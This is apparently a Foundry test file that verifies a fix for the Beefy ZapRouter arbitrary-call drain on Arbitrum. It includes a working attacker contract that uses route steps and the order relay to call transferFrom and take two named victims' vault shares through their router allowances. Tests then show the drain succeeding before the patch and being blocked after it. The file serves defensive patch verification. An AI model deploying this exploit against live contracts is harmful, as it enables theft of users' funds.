// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Beefy ZapRouter arbitrary-route drain (Arbitrum, Aug 2025).
//
// The fix (patch/fix.diff): _executeSteps() and _executeRelay() revert with
// TransferFromForbidden(target) when the payload starts with the ERC20 transferFrom selector.
// The router never pulls tokens itself (the TokenManager and Permit2 do), so such a call could
// only spend an allowance granted to the router. The patched runtime in patch/runtime/<address>.hex
// is the patched source (patch/src/...) compiled with the on-chain contract's exact compiler
// settings, immutables carried over; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-08-BeefyZapRouter_exp --match-path test/BeefyZapRouter_patch.sol -vv

address constant P_VICTIM_A = 0x402a29fbb2F8b21907f89F257f9CDeD90a815a80;
address constant P_VICTIM_B = 0x8BC19C94D8e7f0896507bbb399742DAa1e13d26E;
address constant P_ZAP_ROUTER = 0xf49F7bB6F4F50d272A0914a671895c4384696E5A;
address constant P_TOKEN_MANAGER = 0x3395BDAE49853Bc7Ab9377d2A93f42BC3A18680e;
address constant P_VAULT_A = 0x25071C7Cf437F756a4AF9260aDCe5a639e143F93;
address constant P_VAULT_B = 0x36295709Ebb6df19f6D78127F8D2e5580AE7336f;

uint256 constant P_VAULT_A_AMOUNT = 2_782_482_153_324_467_704_932;
uint256 constant P_VAULT_B_AMOUNT = 2_779_110_877_218_055_686_129;

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IZapRouterP {
    struct Input {
        address token;
        uint256 amount;
    }

    struct Output {
        address token;
        uint256 minOutputAmount;
    }

    struct Relay {
        address target;
        uint256 value;
        bytes data;
    }

    struct StepToken {
        address token;
        int32 index;
    }

    struct Step {
        address target;
        uint256 value;
        bytes data;
        StepToken[] tokens;
    }

    struct Order {
        Input[] inputs;
        Output[] outputs;
        Relay relay;
        address user;
        address recipient;
    }

    function executeOrder(Order calldata order, Step[] calldata route) external payable;
    function tokenManager() external view returns (address);
}

/// The attack from test/BeefyZapRouter_exp.sol (BeefyZapRouterAttack), unchanged in logic.
contract ZapRouterAttacker {
    function run() external {
        IZapRouterP.Order memory order;
        order.inputs = new IZapRouterP.Input[](0);
        order.outputs = new IZapRouterP.Output[](0);
        order.relay = IZapRouterP.Relay({target: address(0), value: 0, data: ""});
        order.user = address(this);
        order.recipient = address(this);

        IZapRouterP.Step[] memory route = new IZapRouterP.Step[](2);
        route[0].target = P_VAULT_A;
        route[0].data = abi.encodeWithSelector(IERC20P.transferFrom.selector, P_VICTIM_A, address(this), P_VAULT_A_AMOUNT);
        route[0].tokens = new IZapRouterP.StepToken[](0);

        route[1].target = P_VAULT_B;
        route[1].data = abi.encodeWithSelector(IERC20P.transferFrom.selector, P_VICTIM_B, address(this), P_VAULT_B_AMOUNT);
        route[1].tokens = new IZapRouterP.StepToken[](0);

        IZapRouterP(P_ZAP_ROUTER).executeOrder(order, route);
    }

    /// Same theft, moved from a route step into the order's trailing relay call.
    function runViaRelay() external {
        IZapRouterP.Order memory order;
        order.inputs = new IZapRouterP.Input[](0);
        order.outputs = new IZapRouterP.Output[](0);
        order.relay = IZapRouterP.Relay({
            target: P_VAULT_A,
            value: 0,
            data: abi.encodeWithSelector(IERC20P.transferFrom.selector, P_VICTIM_A, address(this), P_VAULT_A_AMOUNT)
        });
        order.user = address(this);
        order.recipient = address(this);
        IZapRouterP(P_ZAP_ROUTER).executeOrder(order, new IZapRouterP.Step[](0));
    }
}

contract BeefyZapRouterPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xf49f7bb6f4f50d272a0914a671895c4384696e5a.hex";

    // error TransferFromForbidden(address target) — added by the patch
    bytes4 constant TRANSFER_FROM_FORBIDDEN = bytes4(keccak256("TransferFromForbidden(address)"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 368_133_328);
        vm.label(P_VICTIM_A, "Victim A");
        vm.label(P_VICTIM_B, "Victim B");
        vm.label(P_ZAP_ROUTER, "Beefy ZapRouter");
        vm.label(P_TOKEN_MANAGER, "Beefy TokenManager");
        vm.label(P_VAULT_A, "Beefy Vault A");
        vm.label(P_VAULT_B, "Beefy Vault B");
    }

    function _applyPatch() internal {
        vm.etch(P_ZAP_ROUTER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched router spends both victims' allowances (same attack, same fork block).
    function test_vulnerable_victimsDrained() public {
        uint256 aBefore = IERC20P(P_VAULT_A).balanceOf(P_VICTIM_A);
        uint256 bBefore = IERC20P(P_VAULT_B).balanceOf(P_VICTIM_B);
        ZapRouterAttacker attacker = new ZapRouterAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker Vault A", IERC20P(P_VAULT_A).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker Vault B", IERC20P(P_VAULT_B).balanceOf(address(attacker)), 18);
        assertEq(IERC20P(P_VAULT_A).balanceOf(address(attacker)), P_VAULT_A_AMOUNT, "vault A stolen");
        assertEq(IERC20P(P_VAULT_B).balanceOf(address(attacker)), P_VAULT_B_AMOUNT, "vault B stolen");
        assertEq(aBefore - IERC20P(P_VAULT_A).balanceOf(P_VICTIM_A), P_VAULT_A_AMOUNT, "victim A loss");
        assertEq(bBefore - IERC20P(P_VAULT_B).balanceOf(P_VICTIM_B), P_VAULT_B_AMOUNT, "victim B loss");
    }

    /// The patched router: the same attack reverts and no mooTokens move.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 aBefore = IERC20P(P_VAULT_A).balanceOf(P_VICTIM_A);
        uint256 bBefore = IERC20P(P_VAULT_B).balanceOf(P_VICTIM_B);
        uint256 allowA = IERC20P(P_VAULT_A).allowance(P_VICTIM_A, P_ZAP_ROUTER);
        ZapRouterAttacker attacker = new ZapRouterAttacker();

        vm.expectRevert(abi.encodeWithSelector(TRANSFER_FROM_FORBIDDEN, P_VAULT_A));
        attacker.run();

        emit log_named_decimal_uint("patched: victim A Vault A balance", IERC20P(P_VAULT_A).balanceOf(P_VICTIM_A), 18);
        emit log_named_decimal_uint("patched: victim B Vault B balance", IERC20P(P_VAULT_B).balanceOf(P_VICTIM_B), 18);
        emit log_named_decimal_uint("patched: victim A allowance to router (untouched)", IERC20P(P_VAULT_A).allowance(P_VICTIM_A, P_ZAP_ROUTER), 18);
        assertEq(IERC20P(P_VAULT_A).balanceOf(P_VICTIM_A), aBefore, "victim A keeps its shares");
        assertEq(IERC20P(P_VAULT_B).balanceOf(P_VICTIM_B), bBefore, "victim B keeps its shares");
        assertEq(IERC20P(P_VAULT_A).balanceOf(address(attacker)), 0, "attacker gets nothing (A)");
        assertEq(IERC20P(P_VAULT_B).balanceOf(address(attacker)), 0, "attacker gets nothing (B)");
        assertEq(IERC20P(P_VAULT_A).allowance(P_VICTIM_A, P_ZAP_ROUTER), allowA, "allowance not spent");
    }

    /// The other arbitrary-call surface, the order's relay, refuses transferFrom too.
    function test_patched_relayTransferFromBlocked() public {
        _applyPatch();
        uint256 aBefore = IERC20P(P_VAULT_A).balanceOf(P_VICTIM_A);
        ZapRouterAttacker attacker = new ZapRouterAttacker();
        vm.expectRevert(abi.encodeWithSelector(TRANSFER_FROM_FORBIDDEN, P_VAULT_A));
        attacker.runViaRelay();
        assertEq(IERC20P(P_VAULT_A).balanceOf(P_VICTIM_A), aBefore, "victim A keeps its shares");
    }

    /// An honest zap still works: the user approves the TokenManager (as the router's docs say),
    /// the router pulls the input, runs a step whose payload gets the router's live balance
    /// spliced in, and returns the outputs to the recipient.
    function test_patched_honestZapStillWorks() public {
        _applyPatch();
        assertEq(IZapRouterP(P_ZAP_ROUTER).tokenManager(), P_TOKEN_MANAGER);
        address user = P_VICTIM_A;
        address recipient = makeAddr("recipient");
        address payee = makeAddr("payee");
        uint256 amount = 100e18;
        uint256 userBefore = IERC20P(P_VAULT_A).balanceOf(user);

        vm.prank(user);
        IERC20P(P_VAULT_A).approve(P_TOKEN_MANAGER, amount);

        IZapRouterP.Order memory order;
        order.inputs = new IZapRouterP.Input[](1);
        order.inputs[0] = IZapRouterP.Input({token: P_VAULT_A, amount: amount});
        order.outputs = new IZapRouterP.Output[](1);
        order.outputs[0] = IZapRouterP.Output({token: P_VAULT_A, minOutputAmount: 60e18});
        order.relay = IZapRouterP.Relay({target: address(0), value: 0, data: ""});
        order.user = user;
        order.recipient = recipient;

        // Step: the router moves 40 of the 100 mooTokens it now holds to `payee` (a transfer of
        // its own balance, standing in for a swap/deposit step); the other 60 are the output.
        IZapRouterP.Step[] memory route = new IZapRouterP.Step[](1);
        route[0].target = P_VAULT_A;
        route[0].data = abi.encodeWithSelector(IERC20P.transfer.selector, payee, uint256(40e18));
        route[0].tokens = new IZapRouterP.StepToken[](0);

        vm.prank(user);
        IZapRouterP(P_ZAP_ROUTER).executeOrder(order, route);

        assertEq(IERC20P(P_VAULT_A).balanceOf(user), userBefore - amount, "input pulled via TokenManager");
        assertEq(IERC20P(P_VAULT_A).balanceOf(payee), 40e18, "step executed");
        assertEq(IERC20P(P_VAULT_A).balanceOf(recipient), 60e18, "rest returned to recipient");
        assertEq(IERC20P(P_VAULT_A).balanceOf(P_ZAP_ROUTER), 0, "router keeps nothing");

        // Splice path: a step whose amount word is replaced with the router's full balance.
        uint256 recipientBefore = IERC20P(P_VAULT_A).balanceOf(recipient);
        vm.prank(user);
        IERC20P(P_VAULT_A).approve(P_TOKEN_MANAGER, amount);
        IZapRouterP.StepToken[] memory st = new IZapRouterP.StepToken[](1);
        st[0] = IZapRouterP.StepToken({token: P_VAULT_A, index: 36});
        route[0].data = abi.encodeWithSelector(IERC20P.transfer.selector, payee, uint256(0));
        route[0].tokens = st;
        order.outputs[0].minOutputAmount = 0;
        vm.prank(user);
        IZapRouterP(P_ZAP_ROUTER).executeOrder(order, route);
        assertEq(IERC20P(P_VAULT_A).balanceOf(payee), 40e18 + amount, "spliced balance sent");
        assertEq(IERC20P(P_VAULT_A).balanceOf(recipient), recipientBefore, "nothing left to return");
    }
}
